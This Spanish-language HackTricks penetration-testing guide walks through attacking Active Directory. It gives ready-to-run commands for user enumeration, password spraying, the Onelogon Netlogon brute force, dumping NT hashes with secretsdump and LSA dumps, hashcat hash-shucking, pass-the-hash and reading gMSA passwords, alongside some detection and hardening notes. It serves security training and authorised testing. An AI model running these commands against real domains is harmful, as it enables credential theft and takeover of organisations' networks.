# <span class="translation-source-anchor" id="active-directory-methodology"></span>Metodología de Active Directory

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Descripción general básica

**Active Directory** es una tecnología fundamental que permite a los **administradores de red** crear y gestionar de manera eficiente **dominios**, **usuarios** y **objetos** dentro de una red. Está diseñado para escalar y facilitar la organización de un gran número de usuarios en **grupos** y **subgrupos** manejables, al tiempo que controla los **derechos de acceso** en distintos niveles.

La estructura de **Active Directory** consta de tres capas principales: **dominios**, **árboles** y **bosques**. Un **dominio** engloba una colección de objetos, como **usuarios** o **dispositivos**, que comparten una base de datos común. Los **árboles** son grupos de estos dominios vinculados por una estructura compartida, y un **bosque** representa la colección de varios árboles, interconectados mediante **relaciones de confianza**, que conforman la capa más alta de la estructura organizativa. Se pueden asignar **derechos de acceso** y **comunicación** específicos en cada uno de estos niveles.

Entre los conceptos clave de **Active Directory** se incluyen:

1. **Directorio** : contiene toda la información relativa a los objetos de Active Directory.
2. **Objeto** : designa las entidades del directorio, incluidos **usuarios**, **grupos** o **carpetas compartidas**.
3. **Dominio** : sirve de contenedor para los objetos del directorio; varios dominios pueden coexistir en un **bosque**, cada uno con su propia colección de objetos.
4. **Árbol** : agrupación de dominios que comparten un dominio raíz.
5. **Bosque** : el nivel más alto de la estructura organizativa de Active Directory, compuesto por varios árboles con **relaciones de confianza** entre ellos.

**Active Directory Domain Services (AD DS)** engloba una serie de servicios esenciales para la gestión centralizada y la comunicación dentro de una red. Estos servicios incluyen:

1. **Servicios de dominio** : centralizan el almacenamiento de datos y gestionan las interacciones entre **usuarios** y **dominios**, incluidas las funciones de **autenticación** y **búsqueda** .
2. **Servicios de certificados** : supervisan la creación, distribución y gestión de **certificados digitales** seguros.
3. **Servicios de directorio ligero** : admiten aplicaciones habilitadas para directorios mediante el **protocolo LDAP**.
4. **Servicios de federación de directorios** : ofrecen capacidades de **inicio de sesión único** para autenticar usuarios en varias aplicaciones web durante una misma sesión.
5. **Administración de derechos** : ayuda a proteger material con derechos de autor, regulando su distribución y uso no autorizados.
6. **Servicio DNS** : es esencial para la resolución de **nombres de dominio**.

Para una explicación más detallada, consulta: [**TechTerms - Definición de Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Autenticación Kerberos**

Para aprender a **atacar un AD** , necesitas **comprender** muy bien el **proceso de autenticación Kerberos**.\
[**Lee esta página si aún no sabes cómo funciona.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Guía rápida

Puedes llevar muchas cosas a [https://wadcoms.github.io/](https://wadcoms.github.io) para ver rápidamente qué comandos puedes ejecutar para enumerar o explotar un AD.

> [!WARNING]
> La comunicación Kerberos normalmente **requiere un nombre de dominio completo (FQDN)** para que el cliente pueda obtener un ticket para el SPN correcto. Acceder a una máquina mediante su dirección IP suele hacer que se recurra a NTLM en lugar de Kerberos.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Reconocimiento de Active Directory (sin credenciales ni sesiones)

Si solo tienes acceso a un entorno AD, pero no tienes credenciales ni sesiones, puedes:

- **Hacer una prueba de penetración en la red:**
  - Analiza la red, encuentra máquinas y puertos abiertos, e intenta **explotar vulnerabilidades** o **extraer credenciales** de ellas (por ejemplo, [las impresoras pueden ser objetivos muy interesantes](ad-information-in-printers.md)).
  - La enumeración de DNS podría proporcionar información sobre servidores clave del dominio, como servidores web, impresoras, recursos compartidos, VPN, multimedia, etc.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Consulta la [**metodología general de pruebas de penetración**](../../generic-methodologies-and-resources/pentesting-methodology.md) para obtener más información sobre cómo hacerlo.
- **Comprueba si hay acceso nulo o de invitado en los servicios SMB** (esto no funcionará en versiones modernas de Windows):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Aquí encontrarás una guía más detallada sobre cómo enumerar un servidor SMB:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Enumera LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Aquí encontrarás una guía más detallada sobre cómo enumerar LDAP (presta **especial atención al acceso anónimo**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Envenena la red**
  - Obtén credenciales [**suplantando servicios con Responder**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Accede al host [**aprovechando el ataque de retransmisión**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Obtén credenciales **exponiendo** [**servicios UPnP falsos con evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Extrae nombres de usuario y nombres de documentos internos, redes sociales y servicios (principalmente web) dentro de los entornos de dominio, así como de fuentes disponibles públicamente.
  - Si encuentras los nombres completos de los empleados de la empresa, podrías probar distintas **convenciones de nombres de usuario (**[**lee esto**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Las convenciones más comunes son: _NombreApellido_, _Nombre.Apellido_, _NomApe_ (3 letras de cada uno), _Nom.Ape_, _InicialApellido_, _Inicial.Apellido_, _ApellidoNombre_, _Apellido.Nombre_, _ApellidoInicial_, _Apellido.Inicial_, 3 _letras aleatorias y 3 números aleatorios_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Enumeración de usuarios

- **Enumeración anónima de SMB/LDAP:** Consulta las páginas sobre [**pentesting de SMB**](../../network-services-pentesting/pentesting-smb/index.html) y [**pentesting de LDAP**](../../network-services-pentesting/pentesting-ldap.md).
- **Enumeración con Kerbrute**: Cuando se solicita un **nombre de usuario no válido** , el servidor responde con el código de **error de Kerberos** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, lo que nos permite determinar que el nombre de usuario no era válido. Los **nombres de usuario válidos** provocarán una respuesta **TGT en un AS-REP** o el error _KRB5KDC_ERR_PREAUTH_REQUIRED_, lo que indica que el usuario debe realizar la preautenticación.
- **Sin autenticación mediante MS-NRPC**: uso del nivel de autenticación = 1 (sin autenticación) en la interfaz MS-NRPC (Netlogon) de los controladores de dominio. El método llama a la función `DsrGetDcNameEx2` después de enlazar la interfaz MS-NRPC para comprobar si el usuario o el equipo existen, sin usar credenciales. La herramienta [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) implementa este tipo de enumeración. La investigación se puede consultar [aquí](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **Servidor OWA (Outlook Web Access)**

Si encontraste uno de estos servidores en la red, también puedes realizar una **enumeración de usuarios contra él**. Por ejemplo, podrías usar la herramienta [**MailSniper**](https://github.com/dafthack/MailSniper):

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Puedes encontrar listas de nombres de usuario en [**este repositorio de GitHub**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) y en este otro ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> Sin embargo, deberías tener los **nombres de las personas que trabajan en la empresa** , obtenidos en la fase de reconocimiento que deberías haber realizado antes. Con el nombre y los apellidos, podrías usar el script [**namemash.py**](https://gist.github.com/superkojiman/11076951) para generar posibles nombres de usuario válidos.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Abuso de la lista de permitidos del canal vulnerable de Netlogon (Onelogon)

Incluso después de aplicar el parche de **Zerologon** en el DC, las cuentas incluidas explícitamente en la lista de permitidos aún pueden quedar expuestas al **comportamiento heredado/vulnerable del canal seguro de Netlogon**. La configuración de riesgo es la GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** o el valor de registro correspondiente **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Ese valor es un **descriptor de seguridad SDDL** (consulta [Descriptores de seguridad](security-descriptors.md)). Cualquier cuenta o grupo al que se le haya concedido la ACE pertinente en la DACL puede ser objeto de ataque. Por ejemplo, `O:BAG:BAD:(A;;RC;;;WD)` incluye efectivamente a **Todos** en la lista de permitidos.

Flujo de trabajo práctico para el operador:

1. **Identifica las entidades principales incluidas en la lista de permitidos** comprobando tanto **SYSVOL/GPO** como el **registro activo del DC**.
2. **Resuelve los SID** encontrados en el SDDL para identificar los usuarios/equipos de AD reales y da prioridad a las **cuentas de máquina de los DC**, las **cuentas de confianza** y otras máquinas privilegiadas.
3. Intenta repetidamente la **autenticación MS-NRPC/Netlogon** como la cuenta incluida en la lista de permitidos.
4. Tras acertar, abusa de la **configuración de contraseñas de Netlogon** para restablecer la contraseña de la cuenta objetivo (la PoC pública la establece como una cadena vacía).<sup>[[9]](#references)[[10]](#references)</sup>

Ejemplos rápidos de triaje/laboratorio del artefacto público:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- El **escáner** es útil porque la lista efectiva de permitidos puede estar en **SYSVOL**, en el **registro** o en ambos.
- La propia vía de explotación es importante porque **no requiere privilegios de administrador del dominio** una vez que se ha identificado una cuenta vulnerable.
- Comprometer una **cuenta de máquina de un controlador de dominio** , como `DC$`, es especialmente peligroso, ya que restablecer esa contraseña puede habilitar directamente otras vías para **tomar el control de AD** .
- La **viabilidad de la fuerza bruta** depende del modo: el artefacto público describe un enfoque de meet-in-the-middle, una fuerza bruta de **24 bits** cuando se dispone de otra cuenta de equipo y variantes más lentas de **32 bits** .

Notas sobre detección y refuerzo de seguridad:

- Audita la política de lista de permitidos y elimina todo salvo las excepciones de compatibilidad temporales y expresamente necesarias.
- Supervisa los eventos **System** del DC **5827/5828/5829/5830/5831** para detectar conexiones vulnerables de Netlogon que se denieguen, descubran o permitan explícitamente mediante una política.
- Considera las cuentas de `VulnerableChannelAllowList` como de **alto riesgo** hasta que se elimine la dependencia heredada.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Conocer uno o varios nombres de usuario

Bien, ya sabes que tienes un nombre de usuario válido, pero no contraseñas... Entonces prueba:

- [**ASREPRoast**](asreproast.md): Si un usuario **no tiene** el atributo _DONT_REQ_PREAUTH_ , puedes **solicitar un mensaje AS_REP** para ese usuario, que contendrá datos cifrados mediante una derivación de su contraseña.
- [**Ataque de password spraying**](password-spraying.md): Probemos las **contraseñas más comunes** con cada uno de los usuarios descubiertos; quizá alguno use una contraseña débil (ten en cuenta la política de contraseñas!).
  - Ten en cuenta que también puedes **probar el password spraying en servidores OWA** para intentar acceder a los servidores de correo de los usuarios.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>Envenenamiento de LLMNR/NBT-NS

Es posible que puedas **obtener** algunos **hashes** de desafío que descifrar al **envenenar** algunos protocolos de la **red**:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Relevo NTLM

La enumeración de Active Directory proporciona nombres de usuario, identificadores de correo electrónico y patrones de nomenclatura, posibles hosts y servicios que pueden ser inducidos a autenticarse. Usa ese contexto para identificar [**ataques de retransmisión**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM viables y posibles vías de acceso al entorno de AD.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>Reconocimiento y comprobaciones de la postura de retransmisión con espacios de trabajo de NetExec

- Usa los **espacios de trabajo de `nxcdb`** para mantener el estado del reconocimiento de AD separado por cada operación: `workspace create <name>` crea bases de datos SQLite por protocolo en `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap, etc.). Cambia de vista con `proto smb|mssql|winrm` y muestra los secretos recopilados con `creds`. Al terminar, elimina manualmente los datos confidenciales: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- El descubrimiento rápido de subredes con **`netexec smb <cidr>`** muestra el **dominio**, la **compilación del sistema operativo**, los **requisitos de firma SMB** y la **autenticación nula**. Los miembros que muestran `(signing:False)` son **vulnerables a la retransmisión**, mientras que los DC suelen exigir la firma.
- Genera **nombres de host en /etc/hosts** directamente a partir de los resultados de NetExec para facilitar la selección de objetivos:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Cuando el **reenvío SMB al controlador de dominio está bloqueado** por la firma, sigue analizando la configuración de **LDAP** : `netexec ldap <dc>` destaca `(signing:None)` / un enlace de canal débil. Un controlador de dominio que exige la firma SMB, pero tiene desactivada la firma LDAP, sigue siendo un objetivo viable para el **reenvío a LDAP** en ataques como **RBCD sin SPN**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Filtraciones de credenciales de impresora en el cliente → validación masiva de credenciales del dominio

- A veces, las interfaces web de impresoras/dispositivos **incluyen contraseñas de administrador enmascaradas en HTML**. Ver el código fuente o las herramientas de desarrollo puede revelar el texto sin cifrar (p. ej., `<input value="<password>">`), lo que permite acceder con autenticación básica a repositorios de escaneo/impresión.
- Los trabajos de impresión recuperados pueden contener **documentos de incorporación en texto sin cifrar** con contraseñas individuales. Mantén las correspondencias al probar:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Robar credenciales NTLM

Si puedes **acceder a otros equipos o recursos compartidos** con el **usuario nulo o invitado** , podrías **colocar archivos** (como un archivo SCF) que, si alguien accede a ellos de algún modo, **desencadenarán una autenticación NTLM contra ti** para que puedas **robar** el **desafío NTLM** y descifrarlo:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Ataques de extracción de hashes y candidatos NT

La **extracción de hashes** trata cada hash NT que ya tienes como una contraseña candidata para otros formatos más lentos cuyo material de clave se deriva directamente del hash NT. En vez de forzar contraseñas largas en tickets Kerberos RC4, desafíos NetNTLM o credenciales en caché, introduces los hashes NT en los modos de candidatos NT de Hashcat y dejas que valide la reutilización de contraseñas sin tener que conocer nunca el texto sin cifrar. Esto resulta especialmente eficaz tras comprometer un dominio, cuando puedes recopilar miles de hashes NT actuales e históricos.<sup>[[5]](#references)</sup>

Usa la extracción cuando:

- Tengas un conjunto de hashes NT procedente de DCSync, volcados SAM/SECURITY o almacenes de credenciales y necesites comprobar si se reutilizan en otros dominios/bosques.
- Captures material Kerberos basado en RC4 (`$krb5tgs$23$`, `$krb5asrep$23$`), respuestas NetNTLM o bloques DCC/DCC2.
- Quieras demostrar rápidamente la reutilización de contraseñas largas imposibles de descifrar y cambiar de inmediato a Pass-the-Hash.

La técnica **no funciona** con tipos de cifrado cuyas claves no sean el hash NT (p. ej., Kerberos etype 17/18 AES). Si un dominio exige exclusivamente AES, debes volver a los modos de contraseña habituales.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Crear un conjunto de hashes NT

- **DCSync/NTDS** : usa `secretsdump.py` con el historial para obtener el mayor conjunto posible de hashes NT (y sus valores anteriores):

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Las entradas del historial amplían enormemente el conjunto de candidatos, ya que Microsoft puede almacenar hasta 24 hashes anteriores por cuenta. Para conocer otras formas de obtener secretos NTDS, consulta:

{{#ref}}
dcsync.md
{{#endref}}

- **Volcados de caché de los endpoints** : `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (o `lsadump::sam /patch` de Mimikatz) extrae datos SAM/SECURITY locales e inicios de sesión de dominio en caché (DCC/DCC2). Elimina los duplicados y añade esos hashes a la misma lista `nt_candidates.txt`.
- **Registra los metadatos** : conserva el nombre de usuario/dominio que produjo cada hash (aunque la lista de palabras solo contenga valores hexadecimales). Los hashes coincidentes te indican de inmediato qué principal reutiliza una contraseña cuando Hashcat muestra la candidata ganadora.
- Da prioridad a candidatos del mismo bosque o de un bosque de confianza; así maximizas la probabilidad de coincidencia al aplicar la extracción.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Modos de candidatos NT de Hashcat

| Tipo de hash                                | Modo de contraseña | Modo de candidatos NT |
| ---------------------------------------- | ------------- | ----------------- |
| Credenciales de dominio almacenadas en caché (DCC)          | 1100          | 31500             |
| Credenciales de dominio 2 almacenadas en caché (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Preautenticación AS-REQ de Kerberos 5 etype 23      | 7500          | _N/A_             |
| TGS-REP de Kerberos 5 etype 23 (Kerberoast) | 13100         | 35300             |
| AS-REP de Kerberos 5 etype 23               | 18200         | 35400             |

Notes:

- Las entradas de candidatos NT **deben seguir siendo hashes NT sin procesar de 32 caracteres hexadecimales**. Desactiva los motores de reglas (sin `-r` ni modos híbridos), porque las modificaciones corrompen el material de clave candidato.
- Estos modos no son intrínsecamente más rápidos, pero el espacio de claves de NTLM (unos 30 000 MH/s en un M3 Max) es unas 100 veces más rápido que RC4 de Kerberos (unos 300 MH/s). Probar una lista seleccionada de NT es mucho menos costoso que explorar todo el espacio de contraseñas en el formato lento.
- Usa siempre la **versión más reciente de Hashcat** (`git clone https://github.com/hashcat/hashcat && make install`), porque los modos 31500/31600/35300/35400 se incorporaron hace poco.<sup>[[7]](#references)</sup>
- Actualmente no hay ningún modo NT para la preautenticación AS-REQ, y los etypes AES (19600/19700) requieren la contraseña en texto claro, porque sus claves se derivan mediante PBKDF2 a partir de contraseñas UTF-16LE, no de hashes NT sin procesar.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Ejemplo: Kerberoast RC4 (modo 35300)

1. Captura un TGS RC4 para un SPN de destino con un usuario con pocos privilegios (consulta la página de Kerberoast para obtener más detalles):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Extrae el ticket con tu lista NT:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat deriva la clave RC4 de cada candidato NT y valida el blob `$krb5tgs$23$...`. Si hay coincidencia, se confirma que la cuenta de servicio usa uno de tus hashes NT existentes.

3. Pasa de inmediato a PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Si lo necesitas, puedes recuperar el texto claro más adelante con `hashcat -m 1000 <matched_hash> wordlists/`.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Ejemplo: credenciales almacenadas en caché (modo 31600)

1. Vuelca los inicios de sesión almacenados en caché de una estación de trabajo comprometida:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Copia la línea DCC2 del usuario interesante del dominio en `dcc2_highpriv.txt` y extráela:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Una coincidencia exitosa produce el hash NT que ya conoces de tu lista, lo que demuestra que el usuario almacenado en caché está reutilizando una contraseña. Úsalo directamente para PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) o aplícale fuerza bruta en modo NTLM rápido para recuperar la cadena.

El mismo flujo de trabajo se aplica a las respuestas a desafíos NetNTLM (`-m 27000/27100`) y DCC (`-m 31500`). Una vez identificada una coincidencia, puedes iniciar un ataque de retransmisión, PtH mediante SMB/WMI/WinRM o volver a descifrar el hash NT sin conexión con máscaras o reglas.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Enumeración de Active Directory CON credenciales o sesión

Para esta fase, debes haber **comprometido las credenciales o una sesión de una cuenta de dominio válida.** Si tienes credenciales válidas o un shell como usuario de dominio, **debes recordar que las opciones mencionadas anteriormente siguen siendo opciones para comprometer a otros usuarios**.

Antes de comenzar la enumeración autenticada, comprende el **problema del doble salto de Kerberos**.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Enumeración

Comprometer una cuenta es un **paso importante para evaluar el dominio**, porque permite la **enumeración de Active Directory** autenticada:

En cuanto a [**ASREPRoast**](asreproast.md), ahora puedes encontrar todos los usuarios potencialmente vulnerables, y, en cuanto a [**Password Spraying**](password-spraying.md), puedes obtener una **lista de todos los nombres de usuario** y probar la contraseña de la cuenta comprometida, contraseñas vacías y otras contraseñas nuevas prometedoras.

- Puedes usar la [**línea de comandos para hacer un reconocimiento básico**](../basic-cmd-for-pentesters.md#domain-info)
- También puedes usar [**PowerShell para el reconocimiento**](../basic-powershell-for-pentesters/index.html), que será más sigiloso
- También puedes [**usar PowerView**](../basic-powershell-for-pentesters/powerview.md) para extraer información más detallada
- Otra herramienta excelente para el reconocimiento en Active Directory es [**BloodHound**](bloodhound.md). **No es muy sigilosa** (según los métodos de recopilación que uses), pero **si eso no te preocupa** , sin duda deberías probarla. Averigua dónde pueden conectarse los usuarios mediante RDP, encuentra rutas hacia otros grupos, etc.
  - **Otras herramientas automatizadas de enumeración de AD son:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- [**Registros DNS de AD**](ad-dns-records.md), ya que podrían contener información interesante.
- Una **herramienta con interfaz gráfica** que puedes usar para enumerar el directorio es **AdExplorer.exe** , de la suite **SysInternal** .
- También puedes buscar en la base de datos LDAP con **ldapsearch** para localizar credenciales en los campos _userPassword_ y _unixUserPassword_, o incluso en las notas _description_ e _info_ de los usuarios. Un valor con formato de contraseña, pero sin etiqueta, en _info_ es solo un posible candidato: confirma por separado su propósito y validez, y evita incluir el contenido de las notas en los resultados de la enumeración rutinaria. Consulta [Contraseña en el comentario del usuario de AD en PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment) para conocer otros métodos.
- Revisa los scripts **accesibles** de inicio de sesión del dominio y de asignación de unidades en `\\<dc>\NETLOGON` o `\\<dc>\SYSVOL\<domain>\scripts` cuando la autorización lo permita. [Microsoft documenta](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) la función del recurso compartido NETLOGON como directorio de scripts. Primero enumera los nombres y luego inspecciona solo los scripts pertinentes y legibles, dentro de un límite de tamaño; no vuelques un recurso compartido entero ni muestres valores de credenciales durante la enumeración rutinaria. Una llamada de PowerShell a [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) **no** protege una contraseña literal almacenada en el script. La llamada por sí sola no demuestra que haya un secreto codificado de forma fija: rastrea su entrada real y, después, verifica por separado la cuenta, la validez de las credenciales y los privilegios. Un script de dominio es una revisión de recursos compartidos remotos, independiente de la enumeración del host local.
- Si usas **Linux**, también podrías enumerar el dominio con [**pywerview**](https://github.com/the-useless-one/pywerview).
- También podrías probar herramientas automatizadas como:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Extracción de todos los usuarios del dominio**

  Es muy fácil obtener todos los nombres de usuario del dominio desde Windows (`net user /domain` ,`Get-DomainUser` o `wmic useraccount get name,sid`). En Linux, puedes usar: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` o `enum4linux -a -u "user" -p "password" <DC IP>`

> Aunque esta sección de enumeración parezca breve, es la parte más importante de todas. Consulta los enlaces (sobre todo los de cmd, PowerShell, PowerView y BloodHound), aprende a enumerar un dominio y practica hasta sentirte cómodo. Durante una evaluación, este será el momento clave para encontrar la forma de llegar a DA o decidir que no se puede hacer nada.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Cuentas de equipo precreadas predecibles -> acceso a la contraseña de gMSA

Las cuentas de equipo preparadas para uniones heredadas pueden conservar una contraseña inicial predecible. El módulo `pre2k` de NetExec identifica el valor característico `userAccountControl` `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) e intenta obtener un TGT de Kerberos usando los primeros 14 caracteres del nombre del equipo en minúsculas, sin el `$` final. Considera este valor de UAC un selector de candidatos, en lugar de asumir que pertenecer a **Pre-Windows 2000 Compatible Access** demuestra por sí solo que la contraseña es débil.<sup>[[18]](#references)[[20]](#references)</sup>

Usa la enumeración LDAP autenticada para probar los candidatos y guardar los TGT obtenidos correctamente. `ALL=True` amplía las pruebas más allá de los objetos que coinciden con el filtro predeterminado `4128`.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Si falla el enlace predeterminado/NTLM, eso **no** invalida este hallazgo: prueba con `-k`, un FQDN que resuelva a la DC y un reloj sincronizado con el KDC. Las ejecuciones correctas del módulo guardan las listas de candidatos y los ccaches obtenidos en `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Después de comprometer la entidad de equipo, traza sus pertenencias a grupos anidados y sus permisos salientes. En particular, las entidades incluidas en el descriptor de seguridad `msDS-GroupMSAMembership` de una gMSA pueden leer `msDS-ManagedPassword`; la salida `--gmsa` de NetExec muestra las entidades autorizadas y devuelve el hash NT actual cuando el equipo autenticador tiene autorización.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Luego, evalúa la gMSA recuperada como cualquier otra credencial: inspecciona las pertenencias a grupos locales y del dominio, los derechos de inicio de sesión, los SPN, la delegación y los servicios accesibles antes de intentar pass-the-hash. Esta vía de recuperación basada en ACL es distinta de [Golden gMSA/dMSA](golden-dmsa-gmsa.md), que deriva contraseñas administradas tras comprometer la clave raíz de KDS.<sup>[[20]](#references)</sup>

Una entidad de equipo también puede tener control saliente sobre otros objetos de equipo o grupos. Después de obtener una, inspecciona por separado sus pertenencias a grupos anidados y sus ACL efectivas: un permiso de escritura sobre otro objeto de equipo puede permitir cambiar una cuenta, y los permisos sobre la pertenencia a grupos pueden dar acceso a un rol de inicio de sesión. Una marca de cuenta escalonada, una convención de nomenclatura predecible o una relación `GenericWrite` por sí sola no demuestra la ruta completa.

